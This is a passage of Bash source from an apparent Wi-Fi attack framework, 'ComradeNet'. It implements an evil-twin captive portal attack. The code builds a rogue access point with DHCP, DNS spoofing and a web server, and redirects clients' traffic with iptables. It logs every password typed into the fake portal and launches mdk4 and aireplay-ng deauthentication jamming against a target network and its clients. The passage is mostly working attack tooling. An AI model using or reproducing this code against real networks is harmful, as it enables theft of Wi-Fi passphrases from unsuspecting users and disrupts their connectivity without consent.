" >"$COMRADENETWorkspacePath/kea-dhcp4.conf"

  # Generate configuration for a lighttpd web-server.
  echo "\
server.document-root = \"$COMRADENETWorkspacePath/captive_portal/\"

server.modules = (
    \"mod_access\",
    \"mod_alias\",
    \"mod_accesslog\",
    \"mod_fastcgi\",
    \"mod_redirect\",
    \"mod_rewrite\"
)

accesslog.filename = \"$COMRADENETWorkspacePath/lighttpd.log\"

fastcgi.server = (
    \".php\" => (
        (
            \"bin-path\" => \"/usr/bin/php-cgi\",
            \"socket\" => \"/tmp/comradenet/php.socket\"
        )
    )
)

server.port = 80
server.pid-file = \"/var/run/lighttpd.pid\"
# server.username = \"www\"
# server.groupname = \"www\"

mimetype.assign = (
    \".html\" => \"text/html\",
    \".htm\" => \"text/html\",
    \".txt\" => \"text/plain\",
    \".jpg\" => \"image/jpeg\",
    \".png\" => \"image/png\",
    \".css\" => \"text/css\"
)


server.error-handler-404 = \"/\"

static-file.exclude-extensions = (
    \".fcgi\",
    \".php\",
    \".rb\",
    \"~\",
    \".inc\"
)

index-file.names = (
    \"index.htm\",
    \"index.html\",
    \"index.php\"
)
" >"$COMRADENETWorkspacePath/lighttpd.conf"

  # Configure lighttpd's SSL only if we've got a certificate and its key.
  if [ -f "$COMRADENETWorkspacePath/server.pem" -a -s "$COMRADENETWorkspacePath/server.pem" ]; then
    echo "\
\$SERVER[\"socket\"] == \":443\" {
    ssl.engine = \"enable\"
    ssl.pemfile = \"$COMRADENETWorkspacePath/server.pem\"
}
" >>"$COMRADENETWorkspacePath/lighttpd.conf"
  fi

  if [ "$CaptivePortalConnectivity" = "emulated" ]; then
    echo "\
# The following will emulate Apple's and Google's internet connectivity checks.
# This should help with no-internet-connection warnings in some devices.
\$HTTP[\"host\"] == \"captive.apple.com\" { # Respond with Apple's captive response.
    server.document-root = \"$COMRADENETWorkspacePath/captive_portal/connectivity_responses/Apple/\"
}

# Respond with Google's captive response on certain domains.
# Domains: www.google.com, clients[0-9].google.com, connectivitycheck.gstatic.com, connectivitycheck.android.com, android.clients.google.com, alt[0-9]-mtalk.google.com, mtalk.google.com
\$HTTP[\"host\"] =~ \"((www|(android\.)?clients[0-9]*|(alt[0-9]*-)?mtalk)\.google|connectivitycheck\.(android|gstatic))\.com\" {
    server.document-root = \"$COMRADENETWorkspacePath/captive_portal/connectivity_responses/Google/\"
    url.rewrite-once = ( \"^/generate_204\$\" => \"generate_204.php\" )
}
" >>"$COMRADENETWorkspacePath/lighttpd.conf"
  else
    echo "\
# Redirect all traffic to the captive portal when not emulating a connection.
\$HTTP[\"host\"] != \"captive.gateway.lan\" {
    url.redirect-code = 307
    url.redirect  = (
        \"^/(.*)\" => \"http://captive.gateway.lan/\",
    )
}
" >>"$COMRADENETWorkspacePath/lighttpd.conf"
  fi

  # Create a temporary hosts file to be used with dnsspoof
  echo "\
${CaptivePortalGatewayAddress}	*.*
172.217.5.238	google.com
172.217.13.78	clients3.google.com
172.217.13.78	clients4.google.com
" >"$COMRADENETWorkspacePath/hosts"

  #chmod +x "$COMRADENETWorkspacePath/comradenet_captive_portal_dns.py"

  local -r targetSSIDCleanNormalized=${ComradeNetTargetSSIDClean//"/\\"}
  # Attack arbiter script
  echo "\
#!/usr/bin/env bash

signal_stop_attack() {
    kill -s SIGABRT $$ # Signal STOP ATTACK
    handle_abort_authenticator
}

handle_abort_authenticator() {
    AuthenticatorState=\"aborted\"
}

trap signal_stop_attack SIGINT SIGHUP
trap handle_abort_authenticator SIGABRT

echo -n \"0\"> \"$COMRADENETWorkspacePath/hit.txt\"

# Assure we've got a directory to store net logs into.
if [ ! -d \"$CaptivePortalNetLog\" ]; then
    mkdir -p \"$CaptivePortalNetLog\"
fi

# Assure we've got a directory to store pwd logs into.
if [ ! -d \"$CaptivePortalPassLog\" ]; then
    mkdir -p \"$CaptivePortalPassLog\"
fi

# Make console cursor invisible, cnorm to revert.
tput civis
clear

m=0
h=0
s=0
i=0

AuthenticatorState=\"running\"

startTime=\$(date +%s)

while [ \$AuthenticatorState = \"running\" ]; do
    let s=\$(date +%s)-\$startTime

    d=\`expr \$s / 86400\`
    s=\`expr \$s % 86400\`
    h=\`expr \$s / 3600\`
    s=\`expr \$s % 3600\`
    m=\`expr \$s / 60\`
    s=\`expr \$s % 60\`

    if [ \"\$s\" -le 9 ]; then
        is=\"0\"
    else
        is=
    fi

    if [ \"\$m\" -le 9 ]; then
        im=\"0\"
    else
        im=
    fi

    if [ \"\$h\" -le 9 ]; then
        ih=\"0\"
    else
        ih=
    fi

    if [ -f \"$COMRADENETWorkspacePath/pwdattempt.txt\" -a -s \"$COMRADENETWorkspacePath/pwdattempt.txt\" ]; then
        # Save any new password attempt.
        cat \"$COMRADENETWorkspacePath/pwdattempt.txt\" >> \"$CaptivePortalPassLog/$targetSSIDCleanNormalized-$ComradeNetTargetMAC.log\"

        # Clear logged password attempt.
        echo -n > \"$COMRADENETWorkspacePath/pwdattempt.txt\"
    fi

    if [ -s \"$COMRADENETWorkspacePath/ip_hits\" ]; then
        cat \"$COMRADENETWorkspacePath/ip_hits\" >> \"$CaptivePortalPassLog/$targetSSIDCleanNormalized-$ComradeNetTargetMAC-IP.log\"
        echo \" \" >> \"$CaptivePortalPassLog/$targetSSIDCleanNormalized-$ComradeNetTargetMAC-IP.log\"
        echo -n > \"$COMRADENETWorkspacePath/ip_hits\"
    fi

" >>"$COMRADENETWorkspacePath/captive_portal_authenticator.sh"

  # The portal does not check passwords. Every submitted value is logged
  # and accepted, and the portal keeps running for the next client.
  local -r staticSSID=$(printf "%q" "$ComradeNetTargetSSID" | sed -r 's/\\\ / /g' | sed -r "s/\\\'/\'/g")

  # Show the rogue AP channel separately only when it differs from the target's.
  local -r rogueAPChannel="${CaptivePortalAccessPointChannel:-$ComradeNetTargetChannel}"
  local apChannelInfoLine=""
  if [ "$rogueAPChannel" != "$ComradeNetTargetChannel" ]; then
    apChannelInfoLine="    echo -e \"    AP Channel .....: ${CWht}${rogueAPChannel}${CClr}\""
  fi

  echo "
    echo
    echo -e \"  ACCESS POINT:\"
    printf  \"    SSID ...........: $CWht%s$CClr\\n\" \"$staticSSID\"
    echo -e \"    MAC ............: $CYel$ComradeNetTargetMAC$CClr\"
    echo -e \"    Channel ........: $CWht$ComradeNetTargetChannel$CClr\"
$apChannelInfoLine
    echo -e \"    Vendor .........: $CGrn${ComradeNetTargetMaker:-UNKNOWN}$CClr\"
    echo -e \"    Runtime ........: $CBlu\$ih\$h:\$im\$m:\$is\$s$CClr\"
    echo -e \"    Attempts .......: $CRed\$(cat $COMRADENETWorkspacePath/hit.txt)$CClr\"
    echo -e \"    Clients ........: $CBlu\$(awk -F, 'NR>1 && \$10==0 {print \$2}' \"$CaptivePortalKeaLeases\" 2>/dev/null | sort| uniq | wc -l)$CClr\"
    echo
    echo -e \"  CLIENTS ONLINE:\"
" >>"$COMRADENETWorkspacePath/captive_portal_authenticator.sh"

  if [ "$CaptivePortalAPService" = "airbase-ng" ]; then
    echo "
    readarray -t CaptivePortalLeaseIPs < <(awk -F, 'NR>1 && \$10==0 {print \$1}' \"$CaptivePortalKeaLeases\" 2>/dev/null | sort -u)
    if [ \${#CaptivePortalLeaseIPs[@]} -gt 0 ]; then
        nmap -sn -PR -n \"\${CaptivePortalLeaseIPs[@]}\" &>/dev/null
    fi

    CaptivePortalLeaseMACs=\$(awk -F, 'NR>1 && \$10==0 {print tolower(\$2)}' \"$CaptivePortalKeaLeases\" 2>/dev/null | sort -u)

    x=0
    while read -r LeaseMAC; do
        [ -z \"\$LeaseMAC\" ] && continue

        LeaseIP=\$(awk -F, -v m=\"\$LeaseMAC\" 'NR>1 && \$10==0 && tolower(\$2)==m {print \$1; exit}' \"$CaptivePortalKeaLeases\" 2>/dev/null)
        if [ -z \"\$LeaseIP\" ]; then continue; fi
        if ! ip -4 neigh show \"\$LeaseIP\" 2>/dev/null | grep lladdr | grep -qv FAILED; then continue; fi

        LeaseHost=\$(awk -F, -v m=\"\$LeaseMAC\" 'NR>1 && \$10==0 && tolower(\$2)==m {print \$9; exit}' \"$CaptivePortalKeaLeases\" 2>/dev/null)

        x=\$((\$x+1))

        LeaseMID=\$(macchanger -l | grep \"\$(echo \"\$LeaseMAC\" | cut -d \":\" -f -3)\" | cut -d \" \" -f 5-)
        if [ -z \"\$LeaseMID\" ]; then LeaseMID=\"unknown\"; fi

        echo -e \"$CGrn\$x) $CRed\$LeaseIP $CYel\$LeaseMAC $CGrn\$LeaseHost $CClr($CBlu\$LeaseMID$CClr)\"
    done <<< \"\$CaptivePortalLeaseMACs\"

    echo -ne \"\033[J\033[u\"" >>"$COMRADENETWorkspacePath/captive_portal_authenticator.sh"
  else
    echo "
    CaptivePortalStationMACs=\$(iw dev \"$CaptivePortalAccessInterface\" station dump 2>/dev/null | awk '/^Station/ {print tolower(\$2)}' | sort -u)

    x=0
    while read -r StationMAC; do
        [ -z \"\$StationMAC\" ] && continue

        StationIP=\$(awk -F, -v m=\"\$StationMAC\" 'NR>1 && \$10==0 && tolower(\$2)==m {print \$1; exit}' \"$CaptivePortalKeaLeases\" 2>/dev/null)
        if [ -z \"\$StationIP\" ]; then continue; fi

        StationHost=\$(awk -F, -v m=\"\$StationMAC\" 'NR>1 && \$10==0 && tolower(\$2)==m {print \$9; exit}' \"$CaptivePortalKeaLeases\" 2>/dev/null)

        x=\$((\$x+1))

        StationMID=\$(macchanger -l | grep \"\$(echo \"\$StationMAC\" | cut -d \":\" -f -3)\" | cut -d \" \" -f 5-)
        if [ -z \"\$StationMID\" ]; then StationMID=\"unknown\"; fi

        echo -e \"$CGrn\$x) $CRed\$StationIP $CYel\$StationMAC $CGrn\$StationHost $CClr($CBlu\$StationMID$CClr)\"
    done <<< \"\$CaptivePortalStationMACs\"

    y=0
    while read -r StationMAC; do
        [ -z \"\$StationMAC\" ] && continue

        StationIP=\$(awk -F, -v m=\"\$StationMAC\" 'NR>1 && \$10==0 && tolower(\$2)==m {print \$1; exit}' \"$CaptivePortalKeaLeases\" 2>/dev/null)
        if [ -n \"\$StationIP\" ]; then continue; fi

        if [ \$y -eq 0 ]; then
            echo
            echo -e \"  CLIENTS WITHOUT IP:\"
        fi
        y=\$((\$y+1))

        StationMID=\$(macchanger -l | grep \"\$(echo \"\$StationMAC\" | cut -d \":\" -f -3)\" | cut -d \" \" -f 5-)
        if [ -z \"\$StationMID\" ]; then StationMID=\"unknown\"; fi

        echo -e \"$CGrn\$y) $CYel\$StationMAC $CClr($CBlu\$StationMID$CClr)\"
    done <<< \"\$CaptivePortalStationMACs\"

    echo -ne \"\033[J\033[u\"" >>"$COMRADENETWorkspacePath/captive_portal_authenticator.sh"
  fi

  echo "
    sleep 1" >>"$COMRADENETWorkspacePath/captive_portal_authenticator.sh"

  echo "
done

# The loop only ends when the attack is stopped. The portal stays on.
tput cnorm 2>/dev/null
exit 0
" >>"$COMRADENETWorkspacePath/captive_portal_authenticator.sh"

  chmod +x "$COMRADENETWorkspacePath/captive_portal_authenticator.sh"
}

# Generate the contents for a generic web interface.
# The page is a small landing page for a guest Wi-Fi network. Its files live
# in generic/portal/ and are copied into the workspace, then the language
# strings and the network name are filled in.
captive_portal_generic() {
  local -r htmlSSID=$(captive_portal_html_escape "$ComradeNetTargetSSID")
  local -r portalPath="$COMRADENETWorkspacePath/captive_portal"
  local -r sourcePath="$COMRADENETPath/attacks/Captive Portal/generic/portal"

  mkdir -p "$portalPath"
  cp -r "$sourcePath/." "$portalPath/"

  local -r pageFiles=(
    "$portalPath/index.html"
    "$portalPath/final.html"
    "$portalPath/error.html"
  )

  # Text keys used in the pages. Each key is replaced by its value from the
  # language file (English.lang).
  local -a textKeys=(
    DIALOG_WEB_BRAND DIALOG_WEB_TITLE DIALOG_WEB_LEDE
    DIALOG_WEB_LABEL DIALOG_WEB_PLACEHOLDER DIALOG_WEB_SUBMIT
    DIALOG_WEB_EMPTY DIALOG_WEB_CONNECTING DIALOG_WEB_NOTE
    DIALOG_WEB_HELP_TITLE DIALOG_WEB_HELP_TEXT
    DIALOG_WEB_FOOTER DIALOG_WEB_ERROR DIALOG_WEB_ERROR_TEXT
    DIALOG_WEB_BACK DIALOG_WEB_OK DIALOG_WEB_OK_TEXT DIALOG_WEB_OK_NOTE
    DIALOG_WEB_CLOSE DIALOG_WEB_DIR
  )

  local textKey textValue
  for textKey in "${textKeys[@]}"; do
    textValue=$(captive_portal_sed_replacement "${!textKey}")
    sed -i "s/\\\$$textKey\b/$textValue/g" "${pageFiles[@]}"
  done

  sed -i "s/\\\$htmlSSID/$(captive_portal_sed_replacement "$htmlSSID")/g" \
    "${pageFiles[@]}"
}

captive_portal_unset_routes() {
  if [ -f "$COMRADENETIPTablesBackup" ]; then
    iptables-restore <"$COMRADENETIPTablesBackup" \
      &>> $COMRADENETOutputDevice
  else
    iptables --flush
    iptables --table nat --flush
    iptables --delete-chain
    iptables --table nat --delete-chain
  fi

  # Restore system's original forwarding state
  if [ -f "$COMRADENETWorkspacePath/ip_forward" ]; then
    sysctl -w net.ipv4.ip_forward=$(
      cat "$COMRADENETWorkspacePath/ip_forward"
    ) &>> $COMRADENETOutputDevice
    sandbox_remove_workfile "$COMRADENETWorkspacePath/ip_forward"
  fi

  if [ "$CaptivePortalAccessInterface" ] && [ "$CaptivePortalGatewayAddress" ]; then
    ip addr del "$CaptivePortalGatewayAddress/24" dev "$CaptivePortalAccessInterface" 2>/dev/null
  fi
}

# Set up DHCP / WEB server
# Set up DHCP / WEB server
captive_portal_set_routes() {
  # Give an address to the gateway interface in the rogue network.
  # This makes the interface accessible from the rogue network.
  ip addr add "$CaptivePortalGatewayAddress/24" dev "$CaptivePortalAccessInterface" 2>/dev/null

  # Save the system's routing state to restore later.
  cp "/proc/sys/net/ipv4/ip_forward" "$COMRADENETWorkspacePath/ip_forward"

  # Activate system IPV4 packet routing/forwarding.
  sysctl -w net.ipv4.ip_forward=1 &>$COMRADENETOutputDevice

  iptables --flush
  iptables --table nat --flush
  iptables --delete-chain
  iptables --table nat --delete-chain
  iptables -P FORWARD ACCEPT

  iptables -A INPUT -p tcp --dport 443 -j ACCEPT
  iptables -A INPUT -p tcp --dport 80 -j ACCEPT
  iptables -A INPUT -p udp --dport 53 -j ACCEPT
  iptables -A INPUT -p udp --dport 67 -j ACCEPT

  iptables -t nat -A PREROUTING -p tcp --dport 80 -j DNAT \
    --to-destination $CaptivePortalGatewayAddress:80
  iptables -t nat -A PREROUTING -p tcp --dport 443 -j DNAT \
    --to-destination $CaptivePortalGatewayAddress:443
  iptables -t nat -A POSTROUTING -j MASQUERADE
}

captive_portal_stop_interface() {
  captive_portal_unset_routes

  if [ "$CaptivePortalAPService" ]; then
    ap_service_stop
  fi
}

captive_portal_start_interface() {
  if [ "$CaptivePortalAPService" ]; then
    echo -e "$COMRADENETVLine $CaptivePortalStaringAPServiceNotice"
    ap_service_start || return 1
  else
    comradenet_header

    echo -e "$COMRADENETVLine Configuration for external access point device:"
    echo

    comradenet_target_show

    echo -e "$COMRADENETVLine IPv4 Address: ${CaptivePortalGatewayAddress%.*}.2/24"
    echo -e "$COMRADENETVLine IPv6 Address: Disabled"
    echo -e "$COMRADENETVLine  DHCP Server: $CaptivePortalGatewayAddress"
    echo -e "$COMRADENETVLine   DNS Server: $CaptivePortalGatewayAddress"
    echo

    echo -e "$COMRADENETVLine ${CYel}Assure external AP device is available & configured before continuing!${CClr}"
    if [ ! "$COMRADENETAuto" ]; then
      read -n1 -p "Press any key to continue... " bullshit
    fi
  fi

  echo -e "$COMRADENETVLine $CaptivePortalStaringAPRoutesNotice"
  captive_portal_set_routes &
  sleep 3

  fuser -n tcp -k 53 67 80 443 &>> $COMRADENETOutputDevice
  fuser -n udp -k 53 67 80 443 &>> $COMRADENETOutputDevice
}


# ============================================================ #
# =================== < Parse Parameters > =================== #
# ============================================================ #
if [ ! "$CaptivePortalCLIArguments" ]; then
  if ! CaptivePortalCLIArguments=$(
    getopt --options="a:j:s:c:u:h:n" \
      --longoptions="ap:,jammer:,ssl:,connectivity:,ui:,hash:,network-manager" \
      --name="Captive Portal V$COMRADENETVersion.$COMRADENETRevision" -- "$@"
    ); then
    echo -e "${CRed}Aborted$CClr, parameter error detected..."
    sleep 5
    comradenet_handle_exit
  fi

  declare -r CaptivePortalCLIArguments=$CaptivePortalCLIArguments

  eval set -- "$CaptivePortalCLIArguments" # Set environment parameters.
fi


# ============================================================ #
# ============= < Argument Loaded Configurables > ============ #
# ============================================================ #
while [ "$1" != "" -a "$1" != "--" ]; do
  case "$1" in
    -a|--ap)
      CaptivePortalAccessPointInterfaceOriginal=$2; shift;;
    -j|--jammer)
      CaptivePortalJammerInterfaceOriginal=$2; shift;;
    -s|--ssl)
      CaptivePortalSSLCertificatePath=$2; shift;;
    -c|--connectivity)
      CaptivePortalConnectivity=$2; shift;;
    -u|--ui)
      CaptivePortalUserInterface=$2; shift;;
    -h|--hash)
      # Assuming hash auth-mode here (the only one available as of now).
      # WARNING: If more auth-modes are added, assume hash auth-mode here!
      CaptivePortalHashPath=$2; shift;;
    -n|--network-manager)
      CaptivePortalNetworkManagerShutoff="disabled";;
  esac
  shift # Shift new parameters
done


# ============================================================ #
# ===================== < ComradeNet Hooks > ==================== #
# ============================================================ #
unprep_attack() {
  CaptivePortalState="Not Ready"

  captive_portal_unset_attack
  captive_portal_unset_deauth_target
  captive_portal_unset_user_interface
  captive_portal_unset_connectivity
  captive_portal_unset_certificate
  captive_portal_unset_ap_channel
  captive_portal_unset_ap_interface
  captive_portal_unset_jammer_interface

  # Always return success to allow tracker channel change handling to continue
  return 0
}

# Sets the fake access point identity. Captive Portal does not scan a target:
# the SSID is typed before the attack menu, and the MAC and channel are fixed
# defaults, so there is no target to pick and no jammer.
captive_portal_apply_fixed_target() {
  ComradeNetTargetSSID="${COMRADENETPortalSSID:-$COMRADENETPortalAutoSSID}"
  ComradeNetTargetMAC="${COMRADENETPortalFixedMAC:-02:11:22:33:44:55}"
  ComradeNetTargetRogueMAC="$ComradeNetTargetMAC"
  ComradeNetTargetChannel="${COMRADENETPortalFixedChannel:-6}"
  ComradeNetTargetEncryption="WPA2"
  ComradeNetTargetMaker=""
  ComradeNetTargetSSIDClean=$(comradenet_target_normalize_SSID)

  echo "Captive Portal fixed target: SSID=\"$ComradeNetTargetSSID\" MAC=$ComradeNetTargetMAC Channel=$ComradeNetTargetChannel" \
    >> "$COMRADENETOutputDevice"
}

prep_attack() {
  captive_portal_apply_fixed_target

  # Fixed settings: no handshake file (.cap), no password check, no jammer,
  # no SSL. Only the portal page is asked to the user.
  CaptivePortalJammerInterface=""
  CaptivePortalJammerInterfaceOriginal=""
  option_deauth=""
  CaptivePortalAuthenticatorMode=""
  CaptivePortalHashPath=""
  CaptivePortalAccessPointChannel="${COMRADENETPortalFixedChannel:-6}"
  CaptivePortalAPService="hostapd"
  CaptivePortalSSL="disabled"
  CaptivePortalConnectivity="disconnected"

  local sequence=(
    "set_ap_interface"
    "set_ap_channel"
    "set_ap_service"
    "set_certificate"
    "set_connectivity"
    "set_user_interface"
    "set_attack"
  )

  if ! comradenet_do_sequence captive_portal sequence[@]; then
    return 1
  fi

  CaptivePortalState="Ready"
}

load_attack() {
  local -r configurationPath=$1

  local configuration
  readarray -t configuration < "$configurationPath"

  CaptivePortalJammerInterfaceOriginal=${configuration[0]}
  CaptivePortalAccessPointInterfaceOriginal=${configuration[1]}
  CaptivePortalAPService=${configuration[2]}
  CaptivePortalAuthenticatorMode=${configuration[3]}
  CaptivePortalSSL=${configuration[4]}
  CaptivePortalConnectivity=${configuration[5]}
  CaptivePortalUserInterface=${configuration[6]}

  # Hash authenticator mode configuration.
  CaptivePortalHashPath=${configuration[7]}

  # Target hash information for verification.
  local -r targetHashSSID=${configuration[8]}
  local -r targetHashMAC=${configuration[9]}
  
  # Captive portal jammer type.
  CaptivePortalJammerType=${configuration[10]}
  option_deauth="${CaptivePortalJammerType}"

  # Deauthentication target clients ("all" or a list of client MACs).
  CaptivePortalTargetClients=${configuration[11]:-broadcast}

  # Rogue access point channel (may differ from the target's channel).
  CaptivePortalAccessPointChannel=${configuration[12]}

  # Assure hash is relevant for comradenet's current target.
  # If the hash is no longer relevant, clear to force reset.
  if [ \
    "$targetHashSSID" != "$ComradeNetTargetSSID" -o \
    "$targetHashMAC" != "$ComradeNetTargetMAC" ]; then
    CaptivePortalHashPath=""
  fi
}

save_attack() {
  local -r configurationPath=$1

  # Store/overwrite attack configuration for pause & resume.
  # Order: JammerWI, APWI, APServ, AuthMode, SSL, Conn, UI
  echo "$CaptivePortalJammerInterfaceOriginal" > "$configurationPath"
  echo "$CaptivePortalAccessPointInterfaceOriginal" >> "$configurationPath"
  echo "$CaptivePortalAPService" >> "$configurationPath"
  echo "$CaptivePortalAuthenticatorMode" >> "$configurationPath"
  echo "$CaptivePortalSSL" >> "$configurationPath"
  echo "$CaptivePortalConnectivity" >> "$configurationPath"
  echo "$CaptivePortalUserInterface" >> "$configurationPath"

  # Hash authenticator mode configuration.
  echo "$CaptivePortalHashPath" >> "$configurationPath"

  # Target to verify validity of hash on restore.
  echo "$ComradeNetTargetSSID" >> "$configurationPath"
  echo "$ComradeNetTargetMAC" >> "$configurationPath"
  
  # Captive portal jammer type.
  CaptivePortalJammerType="${option_deauth}"
  echo "$CaptivePortalJammerType" >> "$configurationPath"

  # Deauthentication target clients ("all" or a list of client MACs).
  echo "$CaptivePortalTargetClients" >> "$configurationPath"

  # Rogue access point channel (may differ from the target's channel).
  echo "$CaptivePortalAccessPointChannel" >> "$configurationPath"
}

captive_portal_stop_jammer_service() {
  if [ "$CaptivePortalJammerServiceXtermPID" ]; then
    comradenet_kill_lineage $CaptivePortalJammerServiceXtermPID
    CaptivePortalJammerServiceXtermPID=""
  fi
  sandbox_remove_workfile "$COMRADENETWorkspacePath/mdk4_blacklist.lst"
}

captive_portal_start_jammer_service() {
  if [ "$CaptivePortalJammerServiceXtermPID" ]; then return 0; fi
  # No jammer in the direct portal flow: no target and no deauth method.
  if [ -z "$CaptivePortalJammerInterface" ] || [ -z "$option_deauth" ]; then
    return 0
  fi

  echo -e "$COMRADENETVLine $CaptivePortalStartingJammerServiceNotice"

  local currentMode=$(iw dev "$CaptivePortalJammerInterface" info 2>/dev/null | grep -oP 'type \K\w+')
  if [ "$currentMode" != "monitor" ]; then
    interface_set_mode "$CaptivePortalJammerInterface" monitor &>> $COMRADENETOutputDevice
    sleep 1
  fi

  local targetClients=""
  local targetMode="all"
  case "$CaptivePortalTargetClients" in
    broadcast|"")
      targetMode="broadcast"
      ;;
    all)
      targetMode="all"
      targetClients="${ComradeNetTargetClientsMAC[*]}"
      ;;
    *)
      targetMode="subset"
      targetClients="$CaptivePortalTargetClients"
      ;;
  esac

  if [ "$targetMode" = "all" ] && [ ! "$targetClients" ]; then
    targetMode="broadcast"
  fi

  if [[ $option_deauth -eq 1 ]]; then
    if [ "$targetMode" = "subset" ]; then
      printf '%s\n' $targetClients > "$COMRADENETWorkspacePath/mdk4_blacklist.lst"
      comradenet_window_open CaptivePortalJammerServiceXtermPID \
        "COMRADENET AP Jammer Service [$ComradeNetTargetSSID]" "$BOTTOMRIGHT" "black" "#FF0009" \
        "mdk4 $CaptivePortalJammerInterface d -c $ComradeNetTargetChannel -b \"$COMRADENETWorkspacePath/mdk4_blacklist.lst\""
    else
      comradenet_window_open CaptivePortalJammerServiceXtermPID \
        "COMRADENET AP Jammer Service [$ComradeNetTargetSSID]" "$BOTTOMRIGHT" "black" "#FF0009" \
        "mdk4 $CaptivePortalJammerInterface d -c $ComradeNetTargetChannel -B $ComradeNetTargetMAC"
    fi
  elif [[ $option_deauth -eq 2 ]]; then
    if [ "$targetClients" ]; then
      comradenet_window_open CaptivePortalJammerServiceXtermPID \
        "COMRADENET AP Jammer Service [$ComradeNetTargetSSID]" "$BOTTOMRIGHT" "black" "#FF0009" \
        "for client in $targetClients; do aireplay-ng -0 0 -a $ComradeNetTargetMAC -c \$client --ignore-negative-one $CaptivePortalJammerInterface & done; wait"
    else
      comradenet_window_open CaptivePortalJammerServiceXtermPID \
        "COMRADENET AP Jammer Service [$ComradeNetTargetSSID]" "$BOTTOMRIGHT" "black" "#FF0009" \
        "aireplay-ng -0 0 -a $ComradeNetTargetMAC --ignore-negative-one $CaptivePortalJammerInterface"
    fi
  fi
}

# Resume the AP service and routes without killing DHCP/DNS/web services.
captive_portal_resume_interface() {
  if [ "$CaptivePortalAPService" ]; then
    ap_service_start || return 1
  fi
  captive_portal_set_routes &
  sleep 3
}

pause_attack() {
  if [ "$CaptivePortalState" != "Running" ]; then return 0; fi
  echo "Pausing Captive Portal attack (target AP disappeared)." >> $COMRADENETOutputDevice
  captive_portal_stop_jammer_service
  captive_portal_stop_interface
  CaptivePortalState="Paused"
}

resume_attack() {
  if [ "$CaptivePortalState" != "Paused" ]; then return 0; fi
  echo "Resuming Captive Portal attack (target AP reappeared)." >> $COMRADENETOutputDevice
  captive_portal_resume_interface
  captive_portal_start_jammer_service
  CaptivePortalState="Running"
}

stop_attack() {
  local -r CaptivePortalAuthSuccessFlag="$COMRADENETWorkspacePath/authenticator_success.flag"
  local skip_authenticator_kill=0

  if [ -f "$CaptivePortalAuthSuccessFlag" ]; then
    skip_authenticator_kill=1
    sandbox_remove_workfile "$CaptivePortalAuthSuccessFlag"
  fi

  # Attempt to find PIDs of any running authenticators.
  #local authenticatorPID=$(pgrep
  #local authenticatorPID=$( \
  #  ps a | grep -vE "xterm|grep" | \
  #  grep captive_portal_authenticator.sh | awk '{print $1}' \
  #)

  # Signal any authenticator to stop authentication loop.
  if [ $skip_authenticator_kill -eq 0 ]; then
    # Kill the authenticator xterm window silently.
    if [ "$CaptivePortalAuthenticatorServiceXtermPID" ]; then
      kill $CaptivePortalAuthenticatorServiceXtermPID &> /dev/null
      CaptivePortalAuthenticatorServiceXtermPID=""
    fi
    
    comradenet_kill_lineage "--signal SIGABRT" \
      "captive_portal_authenticator\\.sh" &> /dev/null
    pkill -9 -f "$COMRADENETWorkspacePath/captive_portal_authenticator.sh" \
      &>> $COMRADENETOutputDevice
  fi

  captive_portal_stop_jammer_service

  # Kill captive portal web server log viewer.
  if [ "$CaptivePortalWebServiceXtermPID" ]; then
    comradenet_kill_lineage $CaptivePortalWebServiceXtermPID
    CaptivePortalWebServiceXtermPID="" # Clear service PID
  fi

  # Kill captive portal web server.
  if [ "$CaptivePortalWebServicePID" ]; then
    comradenet_kill_lineage $CaptivePortalWebServicePID
    CaptivePortalWebServicePID="" # Clear service PID
  fi
  # Fallback: kill any lighttpd using comradenet's workspace config (handles daemon-restart edge cases).
  pkill -f "lighttpd.*$COMRADENETWorkspacePath" &>/dev/null || true

  # Kill DNS service if one is found.
  if [ "$CaptivePortalDNSServiceXtermPID" ]; then
    comradenet_kill_lineage $CaptivePortalDNSServiceXtermPID
    CaptivePortalDNSServiceXtermPID="" # Clear parent PID
  fi

  # Kill DHCP service.
  if [ "$CaptivePortalDHCPServiceXtermPID" ]; then
    comradenet_kill_lineage $CaptivePortalDHCPServiceXtermPID
    CaptivePortalDHCPServiceXtermPID="" # Clear parent PID
  fi
  sandbox_remove_workfile "$COMRADENETWorkspacePath/clients.txt"

  captive_portal_stop_interface

  # Start the network-manager if it's disabled.
  if [ "$CaptivePortalNetworkManagerShutoff" != "disabled" ]; then
    if [ -x "$(command -v systemctl)" ]; then
      if [ "$CaptivePortalDisabledNetworkManager" ]; then
        systemctl restart network-manager.service &>> $COMRADENETOutputDevice
        systemctl restart networkmanager.service &>> $COMRADENETOutputDevice
        systemctl restart networking.service &>> $COMRADENETOutputDevice

        # Reset disabled network-manager flag.
        CaptivePortalDisabledNetworkManager=""
      fi
      if [ "$CaptivePortalDisabledResolveD" ]; then
        systemctl restart systemd-resolved.service &>> $COMRADENETOutputDevice

        # Reset disabled network-manager flag.
        CaptivePortalDisabledResolveD=""
      fi
    elif [ -x "$(command -v service)" ]; then
      if [ "$CaptivePortalDisabledNetworkManager" ]; then
        service network-manager restart &>> $COMRADENETOutputDevice
        service networkmanager restart &>> $COMRADENETOutputDevice
        service networking restart &>> $COMRADENETOutputDevice

        # Reset disabled network-manager flag.
        CaptivePortalDisabledNetworkManager=""
      fi
      if [ "$CaptivePortalDisabledResolveD" ]; then
        service systemd-resolved restart &>> $COMRADENETOutputDevice

        # Reset disabled network-manager flag.
        CaptivePortalDisabledResolveD=""
      fi
    fi
  fi

  CaptivePortalState="Stopped"
}

start_attack() {
  if [ "$CaptivePortalState" = "Running" ]; then return 0; fi
  if [ "$CaptivePortalState" != "Ready" ]; then return 1; fi
  CaptivePortalState="Running"

  stop_attack
  CaptivePortalState="Running"  # restore — stop_attack resets it to "Stopped"

  if [ "$CaptivePortalNetworkManagerShutoff" != "disabled" ]; then
    CaptivePortalDisabledNetworkManager=""
    CaptivePortalDisabledResolveD=""
    # Start the network-manager if it's disabled.
    if [ -x "$(command -v systemctl)" ]; then
      if systemctl status network-manager.service &>> $COMRADENETOutputDevice ||
         systemctl status networkmanager.service &>> $COMRADENETOutputDevice; then
        systemctl stop network-manager.service &>> $COMRADENETOutputDevice
        systemctl stop networkmanager.service &>> $COMRADENETOutputDevice
        CaptivePortalDisabledNetworkManager=1
      else
        echo "No network managers appear to be running." >> $COMRADENETOutputDevice
      fi
      if systemctl status systemd-resolved.service &>> $COMRADENETOutputDevice; then
        systemctl stop systemd-resolved.service &>> $COMRADENETOutputDevice
        CaptivePortalDisabledResolveD=1
      else
        echo "No DNS resolvers appear to be running." >> $COMRADENETOutputDevice
      fi
    elif [ -x "$(command -v service)" ]; then
      if service network-manager status &>> $COMRADENETOutputDevice ||
         service networkmanager status &>> $COMRADENETOutputDevice; then
